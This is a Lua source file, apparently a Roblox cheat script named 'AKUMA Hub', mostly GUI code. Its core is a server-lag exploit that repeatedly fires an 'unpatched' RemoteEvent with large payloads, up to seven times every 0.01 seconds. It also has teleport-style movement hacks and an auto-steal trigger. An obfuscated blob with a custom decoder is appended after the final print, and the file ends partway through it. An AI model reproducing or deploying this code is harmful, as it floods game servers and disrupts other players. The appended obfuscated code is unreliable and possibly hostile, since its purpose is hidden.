stealKnob.BackgroundColor3 = WHITE
stealKnob.ZIndex = 4
stealKnob.Parent = stealTrack
corner(stealKnob, 11)

local function paintSteal()
	TweenService:Create(stealKnob, TweenInfo.new(0.16), {
		Position = cfg.autoBrainrot and UDim2.fromOffset(22, 2) or UDim2.fromOffset(2, 2)
	}):Play()
	stealTrack.BackgroundColor3 = cfg.autoBrainrot and ACCENT or CTRL_BG
	stealStroke.Color = cfg.autoBrainrot and HIGHLIGHT or ACCENT
	stealKnob.BackgroundColor3 = cfg.autoBrainrot and Color3.fromRGB(255, 207, 231) or WHITE
end

-- Keybinds
local kbDivider = Instance.new("Frame")
kbDivider.Size = UDim2.new(1, -32, 0, 1)
kbDivider.Position = UDim2.fromOffset(16, 346)
kbDivider.BackgroundColor3 = ACCENT
kbDivider.BackgroundTransparency = 0.4
kbDivider.BorderSizePixel = 0
kbDivider.ZIndex = 3
kbDivider.Parent = Main

local kbTitle = label(Main, "KEYBINDS", 18, 356, UDim2.fromOffset(120, 18), 11, DIM, Enum.Font.GothamBlack)

local kbLagLbl = label(Main, "Toggle Lag", 18, 378, UDim2.fromOffset(130, 24), 13, WHITE, Enum.Font.GothamMedium)
local kbLagBtn = smallBtn(Main, keyName(keybinds.toggleLag), UDim2.new(1, -78, 0, 378), UDim2.fromOffset(62, 26))
kbLagBtn.TextSize = 12
stroke(kbLagBtn, ACCENT, 1.2, 0.2)

local function updateKeybindButtons()
	kbLagBtn.Text = keyName(keybinds.toggleLag)
	kbLagBtn.BackgroundColor3 = CTRL_BG
end

local function startRebind(name, btn)
	rebinding = name
	btn.Text = "..."
	btn.BackgroundColor3 = ACCENT
end

local function cancelRebind()
	rebinding = nil
	updateKeybindButtons()
end

local function applyRebind(name, key)
	if name == "toggleLag" then keybinds.toggleLag = key end
	rebinding = nil
	updateKeybindButtons()
	saveConfig()
end

kbLagBtn.MouseButton1Click:Connect(function()
	if rebinding == "toggleLag" then cancelRebind() else startRebind("toggleLag", kbLagBtn) end
end)

local function setElementsVisible(visible)
	powerLbl.Visible = visible
	powerKLabel.Visible = visible
	powerPresetRow.Visible = visible
	versionBar.Visible = visible
	cfLbl.Visible = visible
	cfV1Btn.Visible = visible
	cfV2Btn.Visible = visible
	studsLbl.Visible = visible
	studsRow.Visible = visible
	stealLbl.Visible = visible
	stealTrack.Visible = visible
	divider.Visible = visible
	kbDivider.Visible = visible
	kbTitle.Visible = visible
	kbLagLbl.Visible = visible
	kbLagBtn.Visible = visible
end

-- ==== PAINEL GUI (tamanho aberta / minimizada + miniatura) ====
local guiEls = {}

local function gAdd(o)
	table.insert(guiEls, o)
	return o
end

-- Cor do GUI
local gLblColor = gAdd(label(Main, "COR DO GUI", 18, 56, UDim2.fromOffset(150, 16), 11, DIM, Enum.Font.GothamBlack))
local colorRow = gAdd(Instance.new("Frame"))
colorRow.Size = UDim2.new(1, -32, 0, 28)
colorRow.Position = UDim2.fromOffset(16, 76)
colorRow.BackgroundTransparency = 1
colorRow.ZIndex = 3
colorRow.Parent = Main

local gLblExp = gAdd(label(Main, "TAMANHO ABERTA", 18, 114, UDim2.fromOffset(150, 16), 11, DIM, Enum.Font.GothamBlack))
local gLblMini = gAdd(label(Main, "TAMANHO MINIMIZADA", 18, 176, UDim2.fromOffset(170, 16), 11, DIM, Enum.Font.GothamBlack))

local function makeValue(y)
	local v = Instance.new("TextLabel")
	v.BackgroundTransparency = 1
	v.Position = UDim2.new(1, -118, 0, y)
	v.Size = UDim2.fromOffset(102, 16)
	v.Font = Enum.Font.GothamBlack
	v.TextSize = 13
	v.TextColor3 = HIGHLIGHT
	v.TextXAlignment = Enum.TextXAlignment.Right
	v.ZIndex = 3
	v.Parent = Main
	return v
end

local gValExp = gAdd(makeValue(114))
local gValMini = gAdd(makeValue(176))

local function makeStepper(y, onStep)
	local row = {}
	row.minus = gAdd(smallBtn(Main, "−", UDim2.fromOffset(16, y), UDim2.fromOffset(40, 32)))
	row.plus = gAdd(smallBtn(Main, "+", UDim2.fromOffset(214, y), UDim2.fromOffset(40, 32)))
	row.minus.TextSize = 18
	row.plus.TextSize = 18
	row.track = gAdd(Instance.new("Frame"))
	row.track.Position = UDim2.fromOffset(66, y + 12)
	row.track.Size = UDim2.fromOffset(138, 8)
	row.track.BackgroundColor3 = CTRL_BG
	row.track.BorderSizePixel = 0
	row.track.ZIndex = 3
	row.track.Parent = Main
	corner(row.track, 4)
	row.fill = Instance.new("Frame")
	row.fill.Size = UDim2.new(0, 0, 1, 0)
	row.fill.BackgroundColor3 = ACCENT
	row.fill.BorderSizePixel = 0
	row.fill.ZIndex = 4
	row.fill.Parent = row.track
	corner(row.fill, 4)
	row.minus.MouseButton1Click:Connect(function() onStep(-1) end)
	row.plus.MouseButton1Click:Connect(function() onStep(1) end)
	return row
end

-- Miniatura
local previewBox = gAdd(Instance.new("Frame"))
previewBox.Position = UDim2.fromOffset(16, 236)
previewBox.Size = UDim2.new(1, -32, 0, 110)
previewBox.BackgroundColor3 = CTRL_BG
previewBox.BackgroundTransparency = 0.1
previewBox.BorderSizePixel = 0
previewBox.ClipsDescendants = true
previewBox.ZIndex = 3
previewBox.Parent = Main
corner(previewBox, 12)
local previewStroke = stroke(previewBox, ACCENT, 1.3, 0.25)

local function makeShape(isMini)
	local f = Instance.new("Frame")
	f.BackgroundColor3 = NAVY
	f.BorderSizePixel = 0
	f.ZIndex = 4
	f.Parent = previewBox
	corner(f, isMini and 4 or 6)
	stroke(f, AVATAR_RING, 1, 0.1)

	local hdr = Instance.new("Frame")
	hdr.Position = UDim2.new(0.08, 0, 0.05, 0)
	hdr.Size = UDim2.new(0.5, 0, 0.05, 0)
	hdr.BackgroundColor3 = SKY_TEXT
	hdr.BackgroundTransparency = 0.3
	hdr.BorderSizePixel = 0
	hdr.ZIndex = 5
	hdr.Parent = f

	local bar = Instance.new("Frame")
	bar.Position = UDim2.new(0.08, 0, isMini and 0.5 or 0.14, 0)
	bar.Size = UDim2.new(0.84, 0, isMini and 0.3 or 0.1, 0)
	bar.BackgroundColor3 = ACCENT
	bar.BorderSizePixel = 0
	bar.ZIndex = 5
	bar.Parent = f
	corner(bar, 3)
	return f
end

local previewExp = makeShape(false)
local previewMini = makeShape(true)

local pExpLbl = label(previewBox, "", 16, 90, UDim2.fromOffset(110, 14), 10, DIM, Enum.Font.GothamBlack)
local pMiniLbl = label(previewBox, "", 140, 90, UDim2.fromOffset(100, 14), 10, DIM, Enum.Font.GothamBlack)

local resetBtn = gAdd(smallBtn(Main, "RESTAURAR PADRÃO", UDim2.fromOffset(16, 358), UDim2.new(1, -32, 0, 32)))
resetBtn.TextSize = 12

local function updatePreview()
	local ew = math.floor(W * guiScale * PREVIEW_K * 0.85)
	local eh = math.floor(H * guiScale * PREVIEW_K * 0.75)
	local mw = math.floor(W * miniScale * PREVIEW_K * 0.85)
	local mh = math.floor(collapsedH * miniScale * PREVIEW_K * 0.75)
	previewExp.Size = UDim2.fromOffset(ew, eh)
	previewExp.Position = UDim2.fromOffset(20, 78 - eh)
	previewMini.Size = UDim2.fromOffset(mw, mh)
	previewMini.Position = UDim2.fromOffset(140, 78 - mh)
	pExpLbl.Text = "ABERTA " .. pct(guiScale)
	pMiniLbl.Text = "MIN " .. pct(miniScale)
end

local guiRow, miniRow

local function refreshGui()
	gValExp.Text = pct(guiScale)
	gValMini.Text = pct(miniScale)
	guiRow.fill.Size = UDim2.new((guiScale - GUI_MIN) / (GUI_MAX - GUI_MIN), 0, 1, 0)
	miniRow.fill.Size = UDim2.new((miniScale - MINI_MIN) / (MINI_MAX - MINI_MIN), 0, 1, 0)
	updatePreview()
end

-- Layout: decide tamanho e escala do Main
local function applyLayout(animate)
	local expanded = guiOpen or not isCollapsed
	local targetSize = expanded and UDim2.fromOffset(W, H) or UDim2.fromOffset(W, collapsedH)
	local targetScale = expanded and guiScale or miniScale
	local targetRadius = expanded and 18 or 28
	local info = TweenInfo.new(0.22, Enum.EasingStyle.Quad)
	if animate then
		TweenService:Create(Main, info, {Size = targetSize}):Play()
		TweenService:Create(uiScale, info, {Scale = targetScale}):Play()
		TweenService:Create(mainCorner, info, {CornerRadius = UDim.new(0, targetRadius)}):Play()
	else
		Main.Size = targetSize
		uiScale.Scale = targetScale
		mainCorner.CornerRadius = UDim.new(0, targetRadius)
	end
	minBtn.Text = isCollapsed and "+" or "−"
end

local function syncContent()
	local showMain = (not isCollapsed) and (not guiOpen)
	setElementsVisible(showMain)
	StartBg.Visible = not guiOpen
	StartBtn.Visible = not guiOpen
	for _, o in ipairs(guiEls) do
		o.Visible = guiOpen
	end
	guiBtn.BackgroundColor3 = guiOpen and ACCENT or CTRL_BG
end

guiRow = makeStepper(134, function(d)
	guiScale = clampScale(guiScale + d * SCALE_STEP, GUI_MIN, GUI_MAX)
	refreshGui()
	applyLayout(false)
	saveConfig()
end)
miniRow = makeStepper(196, function(d)
	miniScale = clampScale(miniScale + d * SCALE_STEP, MINI_MIN, MINI_MAX)
	refreshGui()
	saveConfig()
end)

resetBtn.MouseButton1Click:Connect(function()
	guiScale = GUI_DEF
	miniScale = MINI_DEF
	refreshGui()
	applyLayout(false)
	saveConfig()
end)

local function findTheme(id)
	for _, t in ipairs(THEMES) do
		if t.id == id then return t end
	end
	return THEMES[1]
end

local function paintThemeSwatches()
	for _, info in ipairs(themeSwatches) do
		local on = info.id == currentTheme
		info.stroke.Color = on and WHITE or Color3.fromRGB(0, 0, 0)
		info.stroke.Transparency = on and 0 or 0.55
		info.stroke.Thickness = on and 2 or 1
	end
end

applyTheme = function(id, skipSave)
	local t = findTheme(id)
	currentTheme = t.id
	ACCENT = t.accent
	ACCENT_2 = t.accent2
	HIGHLIGHT = t.highlight
	SKY_TEXT = t.sky
	NAVY = t.navy
	CTRL_BG = t.ctrl
	AVATAR_RING = t.ring
	DIM = t.dim

	-- Fundo e moldura
	Main.BackgroundColor3 = NAVY
	mainStroke.Color = AVATAR_RING
	bgGradient.Color = ColorSequence.new({
		ColorSequenceKeypoint.new(0,    NAVY),
		ColorSequenceKeypoint.new(0.25, CTRL_BG),
		ColorSequenceKeypoint.new(0.50, ACCENT),
		ColorSequenceKeypoint.new(0.75, CTRL_BG),
		ColorSequenceKeypoint.new(1,    NAVY),
	})

	-- Orbs de fundo (eram sempre rosa)
	if themeOrbs then
		local orbCols = {
			Color3.new(math.clamp(ACCENT.R * 0.65, 0, 1), math.clamp(ACCENT.G * 0.65, 0, 1), math.clamp(ACCENT.B * 0.65, 0, 1)),
			ACCENT,
			ACCENT_2,
			HIGHLIGHT,
		}
		for i, orb in ipairs(themeOrbs) do
			if orb and orb.Parent then
				orb.BackgroundColor3 = orbCols[i] or ACCENT
			end
		end
	end

	-- Titulo
	Title.TextColor3 = SKY_TEXT
	titleGradient.Color = ColorSequence.new({
		ColorSequenceKeypoint.new(0,   ACCENT),
		ColorSequenceKeypoint.new(0.5, ACCENT_2),
		ColorSequenceKeypoint.new(1,   HIGHLIGHT),
	})

	-- Botao activate
	startGradIdle = ColorSequence.new({
		ColorSequenceKeypoint.new(0,   CTRL_BG),
		ColorSequenceKeypoint.new(0.5, ACCENT),
		ColorSequenceKeypoint.new(1,   CTRL_BG),
	})
	startGradActive = ColorSequence.new({
		ColorSequenceKeypoint.new(0,   Color3.new(math.clamp(ACCENT.R * 0.7, 0, 1), math.clamp(ACCENT.G * 0.7, 0, 1), math.clamp(ACCENT.B * 0.7, 0, 1))),
		ColorSequenceKeypoint.new(0.5, ACCENT_2),
		ColorSequenceKeypoint.new(1,   Color3.new(math.clamp(ACCENT.R * 0.7, 0, 1), math.clamp(ACCENT.G * 0.7, 0, 1), math.clamp(ACCENT.B * 0.7, 0, 1))),
	})
	startGradient.Color = lagging and startGradActive or startGradIdle
	startStroke.Color = lagging and HIGHLIGHT or ACCENT
	if paintActivate then paintActivate() end

	-- Controles principais
	versionBar.BackgroundColor3 = CTRL_BG
	powerKLabel.TextColor3 = HIGHLIGHT
	if studsVal then studsVal.TextColor3 = HIGHLIGHT end
	if studsRow then studsRow.BackgroundColor3 = CTRL_BG end
	divider.BackgroundColor3 = ACCENT
	kbDivider.BackgroundColor3 = ACCENT
	previewBox.BackgroundColor3 = CTRL_BG
	if previewStroke then previewStroke.Color = ACCENT end
	if guiRow and guiRow.fill then guiRow.fill.BackgroundColor3 = ACCENT; guiRow.track.BackgroundColor3 = CTRL_BG end
	if miniRow and miniRow.fill then miniRow.fill.BackgroundColor3 = ACCENT; miniRow.track.BackgroundColor3 = CTRL_BG end

	-- Subtitulos / labels da aba GUI (antes ficavam rosa/roxo)
	gValExp.TextColor3 = HIGHLIGHT
	gValMini.TextColor3 = HIGHLIGHT
	gLblColor.TextColor3 = DIM
	gLblExp.TextColor3 = DIM
	gLblMini.TextColor3 = DIM
	if pExpLbl then pExpLbl.TextColor3 = DIM end
	if pMiniLbl then pMiniLbl.TextColor3 = DIM end
	kbTitle.TextColor3 = DIM
	powerLbl.TextColor3 = DIM
	stealLbl.TextColor3 = DIM
	cfLbl.TextColor3 = WHITE
	studsLbl.TextColor3 = WHITE
	kbLagLbl.TextColor3 = WHITE
	versionCenter.TextColor3 = WHITE

	-- Setas versao
	leftArrow.BackgroundColor3 = ACCENT
	rightArrow.BackgroundColor3 = ACCENT

	local function recolorBtn(btn, bg)
		if not btn then return end
		btn.BackgroundColor3 = bg or CTRL_BG
		btn.TextColor3 = WHITE
		local st = btn:FindFirstChildOfClass("UIStroke")
		if st then st.Color = ACCENT end
	end

	-- Botoes +/- da aba GUI (tamanho aberta / minimizada) — eram os que ficavam roxos
	if guiRow then
		recolorBtn(guiRow.minus, CTRL_BG)
		recolorBtn(guiRow.plus, CTRL_BG)
	end
	if miniRow then
		recolorBtn(miniRow.minus, CTRL_BG)
		recolorBtn(miniRow.plus, CTRL_BG)
	end

	-- Header / power / studs / keybind / reset
	for _, btn in ipairs({ minBtn, lockBtn, guiBtn, minusPowerBtn, plusPowerBtn, studsMinus, studsPlus, kbLagBtn, resetBtn }) do
		if btn then
			recolorBtn(btn, (btn == guiBtn and guiOpen) and ACCENT or CTRL_BG)
		end
	end

	-- Presets de power: strokes e estado
	if powerPresetStrokes then
		for _, st in pairs(powerPresetStrokes) do
			if st then st.Color = ACCENT end
		end
	end

	-- CFrame / Studs / Steal strokes
	if cfV1Stroke then cfV1Stroke.Color = ACCENT end
	if cfV2Stroke then cfV2Stroke.Color = ACCENT end
	if stealStroke then stealStroke.Color = ACCENT end
	for _, holder in ipairs({ versionBar, studsRow, stealTrack }) do
		if holder then
			local st = holder:FindFirstChildOfClass("UIStroke")
			if st then st.Color = ACCENT end
		end
	end

	-- Varredura geral: qualquer UIStroke restante sob o Main
	for _, d in ipairs(Main:GetDescendants()) do
		if d:IsA("UIStroke") then
			-- nao pinta stroke dos swatches de tema (eles usam WHITE)
			local parentBtn = d.Parent
			local isSwatch = false
			for _, info in ipairs(themeSwatches) do
				if info.btn == parentBtn then isSwatch = true; break end
			end
			if not isSwatch and d ~= mainStroke then
				d.Color = ACCENT
			end
		end
	end
	mainStroke.Color = AVATAR_RING

	-- Preview shapes
	for _, shape in ipairs({ previewExp, previewMini }) do
		if shape then
			shape.BackgroundColor3 = NAVY
			local st = shape:FindFirstChildOfClass("UIStroke")
			if st then st.Color = AVATAR_RING end
			for _, ch in ipairs(shape:GetChildren()) do
				if ch:IsA("Frame") and ch.Size.X.Scale > 0.5 then
					ch.BackgroundColor3 = ACCENT
				elseif ch:IsA("Frame") then
					ch.BackgroundColor3 = SKY_TEXT
				end
			end
		end
	end

	if paintPowerPresets then paintPowerPresets() end
	if paintCFrame then paintCFrame() end
	if paintSteal then paintSteal() end
	if makeLockIcon then makeLockIcon(lockBtn, uiLocked) end
	if updateKeybindButtons then updateKeybindButtons() end
	guiBtn.BackgroundColor3 = guiOpen and ACCENT or CTRL_BG
	paintThemeSwatches()
	if not skipSave then saveConfig() end
end

-- Swatches de cor
do
	local n = #THEMES
	local gap = 4
	local size = math.floor((238 - gap * (n - 1)) / n)
	for i, t in ipairs(THEMES) do
		local b = Instance.new("TextButton")
		b.Size = UDim2.fromOffset(size, 26)
		b.Position = UDim2.fromOffset((i - 1) * (size + gap), 1)
		b.BackgroundColor3 = t.accent
		b.Text = ""
		b.AutoButtonColor = false
		b.Selectable = true
		b.ZIndex = 4
		b.Parent = colorRow
		corner(b, 8)
		local st = stroke(b, WHITE, 1, 0.5)
		themeSwatches[i] = { id = t.id, btn = b, stroke = st }
		b.MouseButton1Click:Connect(function()
			applyTheme(t.id)
		end)
	end
end

local function openGui()
	guiOpen = true
	syncContent()
	refreshGui()
	applyLayout(true)
end

local function closeGui()
	guiOpen = false
	syncContent()
	applyLayout(true)
	saveConfig()
end

guiBtn.MouseButton1Click:Connect(function()
	if guiOpen then closeGui() else openGui() end
end)

-- Packet Logic
local function paintActivate()
	if lagging then
		StartBtn.Text = "DEACTIVATE"
		startGradient.Color = startGradActive
		startStroke.Color = HIGHLIGHT
		mainStroke.Color = ACCENT_2
	else
		StartBtn.Text = "ACTIVATE"
		startGradient.Color = startGradIdle
		startStroke.Color = ACCENT
		mainStroke.Color = AVATAR_RING
	end
	StartBtn.TextColor3 = WHITE
end

local function resolveEvent()
	if Event and Event.Parent then return Event end
	Event = nil
	pcall(function()
		local pkgs = RS:FindFirstChild("Packages")
		local net = pkgs and pkgs:FindFirstChild("Net")
		if not net then return end
		local kids = net:GetChildren()
		-- index 806: the unpatched remote from Unpatched_packet_f3; indices
		-- 6/230 are the old patched ones this replaces, dropped entirely so
		-- resolveEvent can't silently latch onto whatever now sits there.
		for _, idx in ipairs({806}) do
			local c = kids[idx]
			if c and (c:IsA("RemoteEvent") or c:IsA("UnreliableRemoteEvent")) then
				Event = c
				return
			end
		end
	end)
	return Event
end

task.spawn(function()
	for _ = 1, 20 do
		if not ALIVE then return end
		if resolveEvent() then return end
		task.wait(0.5)
	end
end)

local function getPayload(n)
	if n ~= payloadSize then
		payloadSize = n
		payloadCache = table.create(n, function() end)
	end
	return payloadCache
end

local function startLagging()
	if lagging then return end
	if not resolveEvent() then
		warn("[AKUMA] Remote de lag nao encontrado. Aguarde alguns segundos e tente de novo.")
		return
	end
	lagging = true
	paintActivate()

	lagThread = task.spawn(function()
		while lagging and ALIVE do
			if not resolveEvent() then
				task.wait(0.5)
			else
				-- le o power a cada ciclo: mudancas e troca de versao valem na hora
				local payload = getPayload(clampPower(getCurrentPower(), selectedVersion))
				if selectedVersion == 3 then
					-- Method 3 = Zezin Packet Lagger (burst ~7 fires / 0.01s)
					for _ = 1, 7 do
						pcall(function() Event:FireServer(payload) end)
					end
					task.wait(0.01)
				else
					-- Method 1 / Method 2 (YOUT) = single fire
					pcall(function() Event:FireServer(payload) end)
					task.wait(0.05)
				end
			end
		end
	end)
end

local function stopLagging()
	if not lagging then return end
	lagging = false
	if lagThread then
		pcall(task.cancel, lagThread)
		lagThread = nil
	end
	paintActivate()
end

local function flipLag(state)
	if state then startLagging() else stopLagging() end
end

-- Auto Steal
RunService.Heartbeat:Connect(function()
	if not ALIVE then return end
	if not cfg.autoBrainrot then
		brainrotMode = false
		lastBrainrotState = false
		autoStarted = false
		return
	end
	local char = plr.Character
	if not char then return end
	local hum = char:FindFirstChildOfClass("Humanoid")
	if not hum then return end
	local hasBrainrot = hum.WalkSpeed < 25
	if hasBrainrot and not lastBrainrotState then
		lastBrainrotState = true
		brainrotMode = true
		if not lagging then
			autoStarted = true
			startLagging()
		end
	elseif not hasBrainrot and lastBrainrotState then
		lastBrainrotState = false
		brainrotMode = false
		if autoStarted and lagging then
			stopLagging()
		end
		autoStarted = false
	end
end)

-- CFrame
task.spawn(function()
	while gui.Parent do
		if cframeSel == "v1" and lagging then
			local char = LP.Character
			local hrp = char and char:FindFirstChild("HumanoidRootPart")
			local hum = char and char:FindFirstChildOfClass("Humanoid")
			if hrp and hum and hum.Health > 0 and hum.MoveDirection.Magnitude > 0.05 then
				local moveDir = hum.MoveDirection.Unit
				hrp.CFrame = hrp.CFrame + (moveDir * 6)
			end
			task.wait(0.1)
		else
			task.wait(0.05)
		end
	end
end)

-- CFrame V2 (Violette walk)
local cframeV2Conn = nil
local lastV2Walk = 0
local function startV2Walk()
	if cframeV2Conn then return end
	cframeV2Conn = RunService.RenderStepped:Connect(function()
		local char = LP.Character
		if not char then return end
		local hum = char:FindFirstChildOfClass("Humanoid")
		local hrp = char:FindFirstChild("HumanoidRootPart")
		if not hum or not hrp then return end
		local mv = hum.MoveDirection
		if mv.Magnitude > 0 then
			local now = tick()
			if now - lastV2Walk >= V2_DELAY then
				lastV2Walk = now
				hrp.CFrame = hrp.CFrame + (mv * V2_STUDS)
			end
		end
	end)
end
local function stopV2Walk()
	if cframeV2Conn then cframeV2Conn:Disconnect(); cframeV2Conn = nil end
end
task.spawn(function()
	while gui.Parent do
		if cframeSel == "v2" and lagging then startV2Walk() else stopV2Walk() end
		task.wait(0.05)
	end
end)

-- Config
function saveConfig()
	pcall(function()
		if writefile then
			writefile(CONFIG_FILE, HttpService:JSONEncode({
				ActiveOnSteal = cfg.autoBrainrot,
				CFrameEnabled = cframeSel ~= "off",
				CFrameSel = cframeSel,
				CFrameLast = cframeLast,
				IOSPower = iosPower,
				AndroidPower = androidPower,
				YoutPower = youtPower,
				Version = selectedVersion,
				Studs = V2_STUDS,
				MainPosition = {
					XScale = Main.Position.X.Scale,
					XOffset = Main.Position.X.Offset,
					YScale = Main.Position.Y.Scale,
					YOffset = Main.Position.Y.Offset
				},
				Collapsed = isCollapsed,
				Locked = uiLocked,
				GuiSize = guiScale,
				MiniSize = miniScale,
				ToggleLagKey = keybinds.toggleLag.Name,
				Theme = currentTheme,
			}))
		end
	end)
end

local function loadConfig()
	if not (readfile and isfile and isfile(CONFIG_FILE)) then return end
	local ok, saved = pcall(function() return HttpService:JSONDecode(readfile(CONFIG_FILE)) end)
	if not (ok and type(saved) == "table") then return end

	if type(saved.MainPosition) == "table" then
		local p = saved.MainPosition
		Main.Position = UDim2.new(p.XScale or 0.5, p.XOffset or -W/2, p.YScale or 0.5, p.YOffset or -H/2)
	end
	if type(saved.ActiveOnSteal) == "boolean" then
		cfg.autoBrainrot = saved.ActiveOnSteal
	end
	if type(saved.CFrameSel) == "string" and (saved.CFrameSel == "off" or saved.CFrameSel == "v1" or saved.CFrameSel == "v2") then
		cframeSel = saved.CFrameSel
	elseif type(saved.CFrameEnabled) == "boolean" then
		cframeSel = saved.CFrameEnabled and "v1" or "off"
	end
	if saved.CFrameLast == "v1" or saved.CFrameLast == "v2" then cframeLast = saved.CFrameLast end
	if type(saved.IOSPower) == "number" then
		iosPower = clampPower(saved.IOSPower, 1)
	end
	if type(saved.AndroidPower) == "number" then
		androidPower = clampPower(saved.AndroidPower, 2)
	end
	if type(saved.YoutPower) == "number" then
		youtPower = clampPower(saved.YoutPower, 3)
	end
	if type(saved.Version) == "number" and (saved.Version == 1 or saved.Version == 2 or saved.Version == 3) then
		-- migrate: old 2=Zezin→Method3, old 3=YOUT→Method2
		if saved.Version == 2 then
			selectedVersion = 3
		elseif saved.Version == 3 then
			selectedVersion = 2
		else
			selectedVersion = 1
		end
	end
	if type(saved.Studs) == "number" then
		V2_STUDS = math.clamp(math.floor(saved.Studs), STUDS_MIN, STUDS_MAX)
	end
	if type(saved.Locked) == "boolean" then
		uiLocked = saved.Locked
		makeLockIcon(lockBtn, uiLocked)
	end
	if type(saved.GuiSize) == "number" then
		guiScale = clampScale(saved.GuiSize, GUI_MIN, GUI_MAX)
	end
	if type(saved.MiniSize) == "number" then
		miniScale = clampScale(saved.MiniSize, MINI_MIN, MINI_MAX)
	end
	if type(saved.ToggleLagKey) == "string" then
		local k = Enum.KeyCode[saved.ToggleLagKey]
		if k then keybinds.toggleLag = k end
	end
	if type(saved.Collapsed) == "boolean" then
		isCollapsed = saved.Collapsed
	end
	if type(saved.Theme) == "string" then
		currentTheme = saved.Theme
	end
end

-- Connections
StartBtn.MouseButton1Click:Connect(function()
	autoStarted = false
	if lagging then stopLagging() else startLagging() end
end)

cfV1Btn.MouseButton1Click:Connect(function()
	setCFrame(cframeSel == "v1" and "off" or "v1")
end)
cfV2Btn.MouseButton1Click:Connect(function()
	setCFrame(cframeSel == "v2" and "off" or "v2")
end)

stealTrack.MouseButton1Click:Connect(function()
	cfg.autoBrainrot = not cfg.autoBrainrot
	paintSteal()
	saveConfig()
end)

lockBtn.MouseButton1Click:Connect(function()
	uiLocked = not uiLocked
	makeLockIcon(lockBtn, uiLocked)
	saveConfig()
end)

minBtn.MouseButton1Click:Connect(function()
	if guiOpen then
		closeGui()
		return
	end
	isCollapsed = not isCollapsed
	syncContent()
	applyLayout(true)
	saveConfig()
end)

UIS.InputBegan:Connect(function(input, gpe)
	if not ALIVE then return end
	if rebinding then
		local isKey = input.UserInputType == Enum.UserInputType.Keyboard
		local isPad = input.UserInputType.Name:sub(1, 7) == "Gamepad"
		if isKey then
			if UIS:GetFocusedTextBox() then return end
			if input.KeyCode == Enum.KeyCode.Escape then
				cancelRebind()
			else
				applyRebind(rebinding, input.KeyCode)
			end
		elseif isPad and rebinding == "toggleLag" and input.KeyCode ~= Enum.KeyCode.Unknown and not input.KeyCode.Name:find("Thumbstick") then
			if input.KeyCode == Enum.KeyCode.ButtonB then
				cancelRebind() -- B cancela no controle
			else
				applyRebind(rebinding, input.KeyCode)
			end
		end
		return
	end

	if gpe then return end

	if input.KeyCode == keybinds.toggleLag then
		autoStarted = false
		if lagging then stopLagging() else startLagging() end
	end
end)

-- Drag
local function makeDrag(handle, target)
	local dragging, dragStart, startPos
	handle.InputBegan:Connect(function(input)
		if uiLocked then return end
		if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
			dragging = true
			dragStart = input.Position
			startPos = target.Position
		end
	end)
	UIS.InputChanged:Connect(function(input)
		if not dragging then return end
		if input.UserInputType == Enum.UserInputType.MouseMovement or input.UserInputType == Enum.UserInputType.Touch then
			local d = input.Position - dragStart
			target.Position = UDim2.new(startPos.X.Scale, startPos.X.Offset + d.X, startPos.Y.Scale, startPos.Y.Offset + d.Y)
		end
	end)
	UIS.InputEnded:Connect(function(input)
		if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
			if dragging then
				dragging = false
				saveConfig()
			end
		end
	end)
end
makeDrag(header, Main)

gui.Destroying:Connect(function() saveConfig(); ALIVE = false; lagging = false; stopV2Walk() end)

-- Kill-switch para a proxima execucao
ENV.AKUMAStop = function()
	ALIVE = false
	lagging = false
	if lagThread then pcall(task.cancel, lagThread); lagThread = nil end
	stopV2Walk()
	pcall(function() gui:Destroy() end)
end

-- Inicializacao
loadConfig()
paintActivate()
paintSteal()
paintCFrame()
paintVersion()
paintStuds()
applyTheme(currentTheme, true)
updateKeybindButtons()
refreshGui()
syncContent()
applyLayout(false)

print("AKUMA Hub — Method 1/2/3 | Studs | Cores GUI | +/-1K")

local f={"b/$!b-I;RP@OrP8@G,&bF\\`QQG/pWQW8M:82\\44@l=\'cE^","bu#53k<tu6","btKBZ,M^57a/KX<??]@1[7@hn$F,S<U<fdsZ\\H!fC"}for U,D in ipairs({{1;3};{1;2};{3,3}})do while D[1]<D[2]do f[D[1]],f[D[2]],D[1],D[2]=f[D[2]],f[D[1]],D[1]+1,D[2]-1 end end local function U(U)return f[U-26501]end do local U=type local D=table.insert local i=string.len local a=f local T=string.sub local q=string.char local l={["1"]=1;a=55;Q=30;O=28,z=29,B=45,H=36;g=40,I=63,w=23;["7"]=47;c=5,D=43,n=48;["5"]=59;N=7;M=27,v=25;["0"]=50;E=26,["6"]=49,s=53,["+"]=6;W=46;k=12;Y=13;o=42,t=20,["3"]=11;b=10;F=60,C=16;y=58,X=8,K=57,S=2;p=18,L=15,i=44,j=32,f=17,V=52;["2"]=54;J=24,u=35;P=38,["9"]=9;U=34,e=31,d=37,x=22,["/"]=19;T=56;["8"]=61;Z=4,R=51,G=14,["4"]=41;h=0;m=39;A=3;l=21;q=33,r=62}local w={a=27,p=75;[":"]=51,W=4,f=47,U=41;F=22;O=34,L=56;Q=31;b=30,["+"]=19,X=84,["9"]=71;[","]=49,j=60;["8"]=15,[")"]=55;T=0,r=72;Y=62,Z=44;["4"]=13,J=80;h=18,["-"]=23,["?"]=38,["]"]=3;I=37;[";"]=2;n=52;G=32,["^"]=28;H=7,["7"]=17,k=54,["/"]=33;["*"]=58;["0"]=53,S=61;["<"]=24;u=26;["3"]=63;["("]=6;P=82,["."]=59;B=45,l=81,["6"]=83,["`"]=69,["!"]=50,c=20,_=70,["2"]=9,["#"]=64;["5"]=36;E=57;["@"]=12,i=25,["="]=14,["\\"]=35;["\""]=29;d=39,m=66;["%"]=42;A=46,["\'"]=78,g=43;e=40,["&"]=67;M=21,N=10,[">"]=5,D=65;["["]=8;t=16,R=74,o=76;V=11,C=1;s=79,K=73,q=77,["1"]=68;["$"]=48}local R=math.floor local j=table.concat for f=1,#a,1 do local d=a[f]if U(d)=="string"then local U=T(d,1,1)if U=="q"then d=T(d,2)local U=i(d)local w={}local c=1 local Y=0 local L=0 while c<=U do local f=T(d,c,c)local i=l[f]if i then Y=Y+i*(64^((3-L)))L=L+1 if L==4 then L=0 local f=R(Y/65536)local U=R((Y%65536)/256)local i=Y%256 D(w,q(f,U,i))Y=0 end elseif f=="="then D(w,q(R(Y/65536)))if c>=U or T(d,c+1,c+1)~="="then D(w,q(R((Y%65536)/256)))end break end c=c+1 end a[f]=j(w)elseif U=="b"then d=T(d,2)local U=i(d)local l={}local c=1 while c<=U do local f=(U-c)+1 local i=f>=5 and 5 or f local a=0 local j=i>1 for f=0,4,1 do local U if f<i then local 